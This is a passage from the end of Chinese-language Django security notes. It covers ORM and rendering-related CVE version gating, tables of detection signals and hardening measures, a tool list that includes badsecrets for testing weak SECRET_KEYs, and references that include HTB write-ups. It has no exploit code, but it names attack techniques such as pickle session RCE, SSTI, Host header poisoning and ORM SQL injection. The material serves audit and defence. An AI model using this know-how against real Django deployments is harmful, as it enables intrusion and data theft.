- Django ORM 的字段查找、`**request.data` 展开与盲注技巧见 [ORM Injection](../../User%20input/Search/ORM%20Injection/README.md)。

### 9.1.3 条件与失败场景

- 版本门控：CVE-2025-48432 修复于 5.2.2 / 5.1.10 / 4.2.22；CVE-2025-57833 修复于 5.2.6 / 5.1.12 / 4.2.24；CVE-2024-42005 修复于 5.0.8 / 4.2.15；CVE-2024-53908 修复于 5.1.4 / 5.0.10 / 4.2.17。
- `field__has_key='x'` 的常见语法不受 CVE-2024-53908 影响；需要手工 lookup 对象与不可信 `lhs`。
- 输入必须是名字/别名/JSON key，而不是普通值。
- 日志注入是日志完整性问题，不等于 RCE；影响取决于下游日志处理与终端。

## 9.2 源码审计：渲染资源边界

### 9.2.1 机制

Django 2024-08 安全发布记录了三类不同的渲染资源失效：`floatformat` 的数字膨胀（CVE-2024-41989）、`urlize`/`urlizetrunc` 中依赖输入的链接化工作量（CVE-2024-41990），以及包含 `AdminURLFieldWidget` 的 Unicode 重链接化（CVE-2024-41991）<sup>[21]</sup>。

源码审计要把低信任的存储值与请求字段一起追到这些渲染器，包括管理视图。在扩张或重复处理数据的转换点检查输出/工作量上限；仅输入字节限制不能为格式化输出建立上限。先确认已安装版本与有效限制，再把历史公告归因于当前部署。用应用的 worker 隔离、并发与资源限制评估服务影响，并使用厂商支持的发布指引，不要把历史修复版本当作当前升级目标。

### 9.2.2 怎么用

- 追踪 `floatformat`、`urlize`、`urlizetrunc`、`AdminURLFieldWidget` 的调用点，包括 admin。
- 对同一输入测量输出长度与处理时间，比较正常值与数字膨胀/Unicode 重输入。
- 确认版本与限额后再判断公告是否适用；输出上限应设在发生扩张的转换点。

### 9.2.3 条件与失败场景

- 需要低信任值或请求字段到达这些渲染器；没有 sink 不成立。
- 输入字节限制不能证明输出有界；输出可能在一个很小的输入上膨胀。
- 历史公告的修复版本不是当前升级目标；需按支持版本判断。
- 影响取决于 worker 隔离、并发与资源限制；同样的输入在不同部署上后果不同。

---

# 0x0A 防御与工具

## A.1 检测

以下检测项为基于机制推导的保守补充，用于日志、WAF 与代码审查，不是某一漏洞的固定签名：

| 检测点 | 信号 |
|---|---|
| 缓存反序列化 | 缓存目录、数据库表或 Redis 中出现非应用写入的条目；`.djcache` 文件名与预期键不符；FileBasedCache 目录属主/权限异常 |
| 共享缓存 | 同一缓存键在不同身份间返回相同响应体；认证响应缺少 `Vary: Authorization`；手工 `Cache-Control: Private` 大小写异常；带空白的 `Vary: *` |
| Host 头 | `Host` 与 `X-Forwarded-Host` 不一致；仅 `Host` 触发 `SuspiciousOperation`；重置链接或绝对 URL 指向外部域；ASGI 请求中出现下划线 header |
| SSTI | 动态 `Template()`/`Engine.from_string()`/`render_to_string()` 调用；`\|safe`/`format_html()` 用于请求数据；响应中出现模板求值痕迹 |
| 会话 | `sessionid` 为长签名 blob；`SESSION_SERIALIZER` 指向 pickle；`SECRET_KEY` 出现在仓库、`.env` 或错误页 |
| DEBUG | 技术 404/500 页面文案；响应中出现 URLconf、traceback、`Local vars` 或 `Settings` |
| GeoDjango | spatial lookup 参数中出现 raster `str`/`dict`/`bytes`；GDAL 相关外连或文件写入 |
| ORM | `values(*user_keys)`、`values_list(*user_keys)`、`annotate(**user_input)`、`alias(**user_input)`、`FilteredRelation` 别名拼接、`HasKey` 的不可信 `lhs` |
| 渲染 | `floatformat`/`urlize`/`urlizetrunc`/`AdminURLFieldWidget` 处理低信任值；输出长度或处理时间异常 |

代码审查可搜索以下模式：`Template(`、`Engine.from_string(`、`render_to_string(`、`|safe`、`format_html(`、`SESSION_ENGINE`、`PickleSerializer`、`SESSION_SERIALIZER`、`DEBUG`、`request.META['HTTP_HOST']`、`HTTP_X_FORWARDED_HOST`、`values(`、`annotate(`、`alias(`、`FilteredRelation(`、`HasKey(`。

## A.2 加固

以下加固项为基于机制推导的保守补充；版本相关项以官方发布为准。

| 措施 | 理由 |
|---|---|
| 缓存目录、数据库表与 Redis 只允许 Django 服务身份写入，使用 sticky 目录与最小权限；不要与其他租户共享缓存后端 | 防止缓存条目被替换并触发 pickle 反序列化（基于机制推导） |
| 认证响应默认设置 `Cache-Control: private` 或 `no-store`；正确设置 `Vary`；升级到修复版本；用真实缓存命中验证 | 防止认证响应跨身份复用 <sup>[17][18]</sup> |
| 绝对 URL 一律走 `request.get_host()`/`build_absolute_uri()`；不要直接读 `META['HTTP_HOST']` 或 `HTTP_X_FORWARDED_HOST`；配置 `ALLOWED_HOSTS`；代理剥离或覆写 `X-Forwarded-Host`；升级修复 ASGI 别名的版本 | 防止 Host 头投毒与下划线别名绕过 <sup>[5][16]</sup> |
| 不把用户输入当模板串；保持 autoescape；避免对不可信数据使用 `\|safe`/`format_html()` | 消除 DTL SSTI <sup>[8]</sup> |
| 会话保持 `JSONSerializer`；轮换 `SECRET_KEY`/`SECRET_KEY_FALLBACKS`；`SESSION_COOKIE_HTTPONLY` 作为相邻加固，该配置不阻止 pickle 反序列化，只降低会话 cookie 被脚本读取的影响（基于机制推导） | 消除 pickle 会话 RCE <sup>[6][7]</sup> |
| 生产环境 `DEBUG = False`；不要把 `@sensitive_*` 当作 `DEBUG` 下的脱敏；保护 settings 与错误页 | 防止技术页泄露 <sup>[13][15]</sup> |
| GeoDjango 不接受用户可控的 raster `str`/`dict`/`bytes` 进入 spatial lookup；限制 admin 访问 | 防止 GDAL 外连或写文件 <sup>[19][20]</sup> |
| 不把用户可控的字段名、JSON key 或别名传入 `values`/`values_list`/`annotate`/`alias`/`FilteredRelation`/`HasKey`；使用 allowlist；保持框架补丁 | 防止 ORM SQLi <sup>[2][21][22]</sup> |
| 在渲染转换点设置输出/工作量上限；不要只限制输入字节数；用 worker 隔离、并发与资源限制；按厂商支持版本升级 | 防止渲染资源耗尽 <sup>[21]</sup> |

## A.3 工具

| 工具 | 用途 | 入口 |
|---|---|---|
| `badsecrets` | 对 Django 签名 cookie 测试已知或弱的 `SECRET_KEY`；支持 URL 与 cookie 值 | 参考资料 <sup>[9][10]</sup>；用法见 6.1.2 |
| curl | 发送 `Host`/`X-Forwarded-Host` 探测与触发 DEBUG 错误页的请求 | 系统命令 |
| Django 技术错误页 | 指纹版本、确认 `DEBUG`、观察 URLconf 与 traceback 暴露面 | 0x07 |

## 参考资料

- [1] [Django security release – "Django 5.2.2, 5.1.10, 4.2.22 address CVE-2025-48432"](https://www.djangoproject.com/weblog/2025/jun/04/security-releases/)
- [2] [Django security release – "Django 5.2.6, 5.1.12, 4.2.24 address CVE-2025-57833"](https://www.djangoproject.com/weblog/2025/sep/03/security-releases/)
- [3] [0xdf: University (HTB) – Exploiting xhtml2pdf/ReportLab CVE-2023-33733 to gain RCE and pivot into AD](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [4] [Django docs – QuerySet.values()](https://docs.djangoproject.com/en/6.0/ref/models/querysets/#values)
- [5] [Django docs – Security in Django](https://docs.djangoproject.com/en/6.0/topics/security/)
- [6] [Django docs – Sessions](https://docs.djangoproject.com/en/6.0/topics/http/sessions/)
- [7] [Django docs – Signing](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [8] [0xdf: HackNet (HTB) — HTML Attribute Injection → Django SSTI → QuerySet.values data dump → Pickle FileBasedCache RCE](https://0xdf.gitlab.io/2026/01/17/htb-hacknet.html)
- [9] [Black Lantern Security – Introducing Badsecrets](https://blog.blacklanternsecurity.com/p/introducing-badsecrets)
- [10] [badsecrets project repository](https://github.com/blacklanternsecurity/badsecrets)
- [11] [Sour Pickles: A Serialised Exploitation Guide in One Part (Marco Slaviero, Black Hat USA 2011)](https://media.blackhat.com/bh-us-11/Slaviero/BH_US_11_Slaviero_Sour_Pickles_Slides.pdf)
- [12] [Django disclosed on HackerOne: Deserialization of potentially malicious data to RCE](https://hackerone.com/reports/1415436)
- [13] [Django docs - Settings, DEBUG](https://docs.djangoproject.com/en/stable/ref/settings/#debug)
- [14] [Django source - technical 404 and 500 templates](https://github.com/django/django/tree/main/django/views/templates)
- [15] [Django source - django/views/debug.py](https://github.com/django/django/blob/main/django/views/debug.py)
- [16] [Django security release - ASGI header aliasing (CVE-2026-3902)](https://www.djangoproject.com/weblog/2026/apr/07/security-releases/)
- [17] [Django security release - cache variation and private directives (CVE-2026-35193 / CVE-2026-8404 / CVE-2026-48587)](https://www.djangoproject.com/weblog/2026/jun/03/security-releases/)
- [18] [Django 6.0.7 release notes - cached Set-Cookie response (CVE-2026-48588)](https://github.com/django/django/blob/main/docs/releases/6.0.7.txt)
- [19] [Django security release - spatial lookup raster inputs (CVE-2026-15307)](https://www.djangoproject.com/weblog/2026/aug/04/security-releases/)
- [20] [Django security release - spatial lookup byte values (CVE-2026-87890)](https://www.djangoproject.com/weblog/2026/oct/06/security-releases/)
- [21] [Django security release (2024-08-06) - CVE-2024-41989 / CVE-2024-41990 / CVE-2024-41991 / CVE-2024-42005](https://www.djangoproject.com/weblog/2024/aug/06/security-releases/)
- [22] [Django security release (2024-12-04) - CVE-2024-53908](https://www.djangoproject.com/weblog/2024/dec/04/security-releases/)
- [23] [Django docs - Cache framework: Filesystem caching](https://docs.djangoproject.com/en/6.0/topics/cache/#filesystem-caching)
- [24] [Django source - django/core/cache/backends/redis.py (commit 48a1929)](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/redis.py#L12)
- [25] [Django source - django/core/cache/backends/locmem.py](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/locmem.py#L16)
- [26] [Django source - django/core/cache/backends/filebased.py](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/filebased.py#L16)
- [27] [Django source - django/core/cache/backends/db.py](https://github.com/django/django/blob/48a1929ca050f1333927860ff561f6371706968a/django/core/cache/backends/db.py#L95)
- [28] [GitHub Advisory Database - Reportlab vulnerable to remote code execution (CVE-2023-33733, GHSA-9q9m-c65c-37pq)](https://github.com/advisories/GHSA-9q9m-c65c-37pq)